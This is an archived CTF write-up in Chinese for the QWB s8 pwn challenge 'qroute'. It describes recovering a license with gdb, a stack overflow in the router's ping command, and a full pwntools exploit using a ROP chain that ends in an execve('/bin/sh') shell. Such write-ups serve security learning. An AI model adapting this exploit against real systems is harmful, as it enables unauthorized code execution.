---
title: QWB-s8 qroute
author: Berial
blog_name: Berial's Blog
blog_url: https://berial.cn/
source_url: https://berial.cn/posts/QWB-s8-qroute.html
published_at: '2024-11-07'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- Hexo Theme Redefine
- Pwn
- WriteUPs
- QWB
summary: Berial's Blog Of Pwn.
license: 版权归原作者所有
content_hash: sha256:c05b9fcb78a4323998d09d0561f409fd63c5cffc7598246bbacf9811bebb56fb
---

> **原文标题**：QWB-s8 qroute
> **作者 / 博客**：Berial（[Berial's Blog](https://berial.cn/)）
> **原文链接**：<https://berial.cn/posts/QWB-s8-qroute.html>
> **发布日期**：2024-11-07 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

在本次强网杯中这道qroute我们队伍并没有做出来，是赛后复现的

# 程序分析

由于这道题目是由go语言进行编写的，IDA中的代码并不是特别好分析，所以这次采用动静结合的方式进行分析，在分析中发现一部分功能需要进入config模式，但是进入该模式需要验证license，根据程序中的一些函数名猜测license加密用的可能是rc4，但是由于他的key在IDA中可以看到是固定的，所以我们利用gdb进行调试可以调试出license。

## 寻找license

![image-20241107143815972](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20241107143815972.png)

image-20241107143815972

我们将断点定在加密函数执行完毕，观察此时寄存器的值

![image-20241107143805009](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20241107143805009.png)

image-20241107143805009

这便是license的值，可以运行程序进行验证

![image-20241107143905123](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20241107143905123.png)

image-20241107143905123

## 思维导图

![image-20241107144826240](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20241107144826240.png)

image-20241107144826240

# 漏洞分析

在搜索同类题目之后发现。该类题目大多都是ping处存在栈溢出漏洞，比赛也是重点放在该部分，但是并没有找到溢出点。是赛后复现出的。

在分析ping函数的时候，发现了v70会进行长度检测，应该是我们输入的内容，将其改名为rop，之后后面的代码就会很明显的看到其实是有一个栈溢出的

![image-20241108123743995](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20241108123743995.png)

image-20241108123743995

![image-20241108123851181](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20241108123851181.png)

image-20241108123851181

在前面有一个

![image-20241108123907963](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20241108123907963.png)

image-20241108123907963

是处理IP地址中的`.`的，尝试使用`.`进行阶段，发现可以绕过长度检测，接着就是构造ROP链，在这个go程序中没有比较好用的gadget，只能东拼西凑了。。。。

需要注意的是，即使构造出rop链也不可以超过0x3f大小，可以使用`.`进行隔断

# exp：

```iseeu
from pwn import *
from LibcSearcher import *
import ctypes
from struct import pack
import numpy as np
from ctypes import *
from math import log
import warnings
banary = "./pwn"
elf = ELF(banary)
# libc = ELF("./libc-2.35.so")
#libc=ELF("/home/berial/libc/64bit/libc-2.27.so")
#libc=ELF("/home/berial/libc/64bit/libc-2.23.so")
#libc=ELF("/home/berial/libc/32bit/libc-2.27.so")
#libc=ELF("/home/berial/libc/32bit/libc-2.23.so")
#libc=ELF("/home/berial/glibc-all-in-one/libs/2.23-0ubuntu3_amd64/libc-2.23.so")
#libc=ELF("/home/berial/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so")
#libc=ELF("/home/berial/glibc-all-in-one/libs/2.27-3ubuntu1_amd64/libc-2.27.so")
# warnings.filterwarnings("ignore", category=BytesWarning)
context(log_level = 'debug', os = 'linux', arch = 'amd64')
# context(os = 'linux', arch = 'amd64')
#context(log_level = 'debug', os = 'linux', arch = 'i386')

def debug(a=''):
    if a != '':
        gdb.attach(io, a)
        pause()
    else:
        gdb.attach(io)
        pause()
def cal(x, y):
    return ((x - y) + 0x10000) % 0x10000
def get_sb():
    return base + libc.sym['system'], base + next(libc.search(b'/bin/sh\x00'))
#----------------------------------------------------------------
s = lambda data : io.send(data)
sl = lambda data : io.sendline(data)
sa = lambda text, data : io.sendafter(text, data)
sla = lambda text, data : io.sendlineafter(text, data)
r = lambda : io.recv()
ru = lambda text : io.recvuntil(text)
rud = lambda text: io.recvuntil(text, drop=True)
rl = lambda : io.recvline()
uu32 = lambda : u32(io.recvuntil(b"\xf7")[-4:].ljust(4, b'\x00'))
uu64 = lambda : u64(io.recvuntil(b"\x7f")[-6:].ljust(8, b"\x00"))
iuu32 = lambda : int(io.recv(10),16)
iuu64 = lambda : int(io.recv(6),16)
uheap = lambda : u64(io.recv(6).ljust(8,b'\x00'))
lg = lambda addr : log.info(addr)
ia = lambda : io.interactive()
lss = lambda s :log.success('\033[1;31;40m%s --> 0x%x \033[0m' % (s, eval(s)))
p = lambda s: print('\033[1;31;40m%s --> 0x%x \033[0m' % (s, eval(s)))
#----------------------------------------------------------------
url = '1.95.68.23:58924'
local = 1
if local:
    io = process(banary)
    #io = process(banary, env={LD_LIBRARY:'./libc.so'})
    #io = process(banary,stdin=PTY,raw=False)
else:
    io = remote(*url.replace(':', ' ').split())
#----------------------------------------------------------------
def cert(lisence):
    sla("Router# ", b'cert ' + lisence)
    ru("Authorization successful.\n")
def conf_t():
    sla("Router# ", b'configure')
    ru("Entered configuration mode.\n")
def set_cmd(cmd,
            dns1=None, dns2=None,
            route=None, via=None, interface_a=None,
            interface_b=None, ip=None, MAC=None, status=None):
    if cmd == b'dns':
        if dns1 and dns2:
            sla("Router(config)# ", b'set dns ' + str(dns1).encode() + b' ' + str(dns2).encode())
    elif cmd == b'route':
        if route and via and interface_a:
            sla("Router(config)# ", b'set route ' + str(route).encode() +
                b' ' + str(via).encode() + b' ' + str(interface_a).encode())
    elif cmd == b'interface':
        if interface_b and ip and MAC and status:
            sla("Router(config)# ", b'set interface ' + str(interface_b).encode() +
                b' ' + str(ip).encode() + b' ' + str(MAC).encode() + b' ' + str(status).encode())
    else:
        print("Error: Unknown command.")
def set_route(route):
    io.sendlineafter("Router",b"set route " + route)

def set_dns(dns,ip):
    io.sendlineafter(b"Router",b"set dns " + dns + b" " + ip)

def _exit():
    sla("Router(config)# ", b'exit')

# ----------------------------------------------------------------
script = '''
    b *0x4D8FFD\n
    # b *0x4D6AA0\n
    # b *0x4D81B1\n
    b *0x43fac9\n
    b *0x4D8587\n
    b *0x004D858C\n
    b *0x0x48DB60
    '''
# gdb.attach(io, script)

lisence = b'4ceb539da109caf8eea7'
cert(lisence)
conf_t()
#---------
pop_rbx = 0x461dc1
pop_rcx = 0x433347
pop_rbp = 0x401030
read = 0x48DB60
leave_ret = 0x4a721a
bss = elf.bss() + 0x800
pop_rdi = 0x4c23dd
pop_rax_ret6 = 0x47afe4
mov_rsi_rax_ret = 0x41054f
pop_rax_pop_rbp_ret = 0x405368
#---------

payload = b"."*0x207# + b'F'*0x800
payload += p64(pop_rbp) + p64(bss)
payload += p64(pop_rcx) + p64(0x200)
payload += p64(pop_rbx) + p64(bss)
payload += p64(read) + b'\x1a\x72\x4a\x00\x00'

# payload +=

set_dns(payload,b'1.1.1.1')
# set_cmd(b'dns', dns1 = payload, dns2 = b'1.1.1.1')
# set_route(b"A"*0x3f+b" BBBBB 1")
# set_cmd(b'route', route = b'A'*0x3f, via = b'BBBBB', interface_a = b'1')
# sla("Router(config)# ", b'exec ping host ' + b'A'*0x3f)

sla("Router(config)# ", b'exec ping host ' + payload)
syscall = 0x004735A9
payload = p64(0)
payload += p64(pop_rax_pop_rbp_ret) + p64(0x3b) + p64(0)
payload += p64(pop_rbx) + p64(bss+0x100)
payload += p64(syscall)
s(payload.ljust(0x100,b"\x00")+b"/bin/sh\x00")

# debug()
ia()
```
